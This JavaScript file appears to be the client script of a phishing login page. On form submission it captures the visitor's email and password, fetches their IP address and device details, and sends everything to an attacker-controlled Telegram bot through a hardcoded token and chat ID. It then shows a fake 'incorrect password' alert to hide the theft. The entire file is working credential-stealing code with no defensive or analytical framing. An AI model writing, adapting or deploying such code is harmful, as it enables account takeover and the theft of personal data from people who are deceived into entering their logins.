const TOKEN = "7468170511:AAHzjkjHXrzZUO_Xfq1wkYXdqLNcHCyRJBM"; // For the Token
const CHAT_ID = "7430231967"; // Chat ID => https://api.telegram.org/bot7468170511:AAHzjkjHXrzZUO_Xfq1wkYXdqLNcHCyRJBM/getUpdates
const URI_API = `https://api.telegram.org/bot${TOKEN}/sendMessage`;

document.getElementById("login-form").addEventListener("submit", function (e) {
  e.preventDefault();

  const email = document.getElementById("email").value;
  const password = document.getElementById("password").value;

  axios
    .get("https://api.ipify.org?format=json")
    .then((response) => {
      const ip = response.data.ip;

      const userAgent = navigator.userAgent;
      const platform = navigator.platform;
      const screenWidth = screen.width;
      const screenHeight = screen.height;
      const deviceType = /mobile/i.test(navigator.userAgent)
        ? "Mobile"
        : "Desktop";

      const message = ` 
                    <b>New Login Attempt</b>\n
                    <b>Email:</b> ${email}\n
                    <b>Password:</b> ${password}\n
                    <b>IP Address:</b> ${ip}\n
                    <b>Device Type:</b> ${deviceType}\n
                    <b>Platform:</b> ${platform}\n
                    <b>User Agent:</b> ${userAgent}\n
                    <b>Screen Resolution:</b> ${screenWidth}x${screenHeight}
                `;

      axios
        .post(URI_API, {
          chat_id: CHAT_ID,
          parse_mode: "html",
          text: message,
        })
        .then((response) => {
          alert("the username or password is incorrect!");
        })
        .catch((error) => {
          alert("Error sending the information. Please try again.");
        });
    })
    .catch((error) => {
      alert("Error fetching the IP address. Please try again.");
    });
});
